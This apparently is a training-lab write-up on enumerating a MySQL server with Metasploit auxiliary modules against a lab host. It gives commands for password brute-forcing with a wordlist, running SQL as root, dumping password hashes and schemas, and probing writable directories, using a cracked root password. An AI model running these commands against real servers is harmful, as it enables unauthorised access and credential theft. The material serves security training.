# MySQL Enumeration

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine running a MySQL service will be accessible at **demo.ine.local**.

**Objective:** Your task is to run the following auxiliary modules against the target:

* auxiliary/scanner/mysql/mysql\_version
* auxiliary/scanner/mysql/mysql\_login
* auxiliary/admin/mysql/mysql\_enum
* auxiliary/admin/mysql/mysql\_sql
* auxiliary/scanner/mysql/mysql\_file\_enum
* auxiliary/scanner/mysql/mysql\_hashdump
* auxiliary/scanner/mysql/mysql\_schemadump
* auxiliary/scanner/mysql/mysql\_writable\_dirs

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework

## Writeup

### auxiliary/scanner/mysql/mysql\_version

```sh
use auxiliary/scanner/mysql/mysql_version
set RHOSTS demo.ine.local
run
```

<figure><img src="../../../../.gitbook/assets/image (132).png" alt=""><figcaption></figcaption></figure>

### auxiliary/scanner/mysql/mysql\_login

```sh
use auxiliary/scanner/mysql/mysql_login
set RHOSTS demo.ine.local
set USERNAME root
set PASS_FILE /usr/share/wordlists/metasploit/unix_passwords.txt
set STOP_ON_SUCCESS true
run
```

<figure><img src="../../../../.gitbook/assets/image (133).png" alt=""><figcaption></figcaption></figure>

### auxiliary/admin/mysql/mysql\_enum

```sh
use auxiliary/admin/mysql/mysql_enum
set RHOSTS demo.ine.local
set USERNAME root
set PASSWORD twinkle
run
```

<figure><img src="../../../../.gitbook/assets/image (134).png" alt=""><figcaption></figcaption></figure>

### auxiliary/admin/mysql/mysql\_sql

```sh
use auxiliary/admin/mysql/mysql_sql
set RHOSTS demo.ine.local
set USERNAME root
set PASSWORD twinkle
set SQL "SHOW DATABASES;"
run
```

<figure><img src="../../../../.gitbook/assets/image (135).png" alt=""><figcaption></figcaption></figure>

### auxiliary/scanner/mysql/mysql\_file\_enum

```sh
use auxiliary/scanner/mysql/mysql_file_enum
set RHOSTS demo.ine.local
set USERNAME root
set PASSWORD twinkle
set FILE_LIST /usr/share/metasploit-framework/data/wordlists/directory.txt
set VERBOSE true
run
```

<figure><img src="../../../../.gitbook/assets/image (136).png" alt=""><figcaption></figcaption></figure>

### auxiliary/scanner/mysql/mysql\_hashdump

```sh
use auxiliary/scanner/mysql/mysql_hashdump
set RHOSTS demo.ine.local
set USERNAME root
set PASSWORD twinkle
run
```

<figure><img src="../../../../.gitbook/assets/image (137).png" alt=""><figcaption></figcaption></figure>

### auxiliary/scanner/mysql/mysql\_schemadump

```sh
use auxiliary/scanner/mysql/mysql_schemadump
set RHOSTS demo.ine.local
set USERNAME root
set PASSWORD password
run
```

<figure><img src="../../../../.gitbook/assets/image (138).png" alt=""><figcaption></figcaption></figure>

### auxiliary/scanner/mysql/mysql\_writable\_dirs

```sh
use auxiliary/scanner/mysql/mysql_writable_dirs
set RHOSTS demo.ine.local
set USERNAME root
set PASSWORD password
set DIR_LIST /usr/share/metasploit-framework/data/wordlists/directory.txt
run
```

<figure><img src="../../../../.gitbook/assets/image (139).png" alt=""><figcaption></figcaption></figure>
